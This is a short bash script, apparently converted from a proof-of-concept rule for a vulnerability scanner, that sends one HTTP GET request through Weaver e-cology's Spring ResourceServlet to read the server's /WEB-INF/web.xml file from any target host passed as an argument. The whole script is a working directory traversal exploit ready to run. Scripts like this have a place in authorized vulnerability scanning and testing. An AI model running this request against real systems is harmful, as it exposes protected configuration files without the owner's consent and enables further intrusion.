#!/bin/bash
# Converted from pocs\ecology-springframework-directory-traversal.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/weaver/org.springframework.web.servlet.ResourceServlet?resource=/WEB-INF/web.xml"
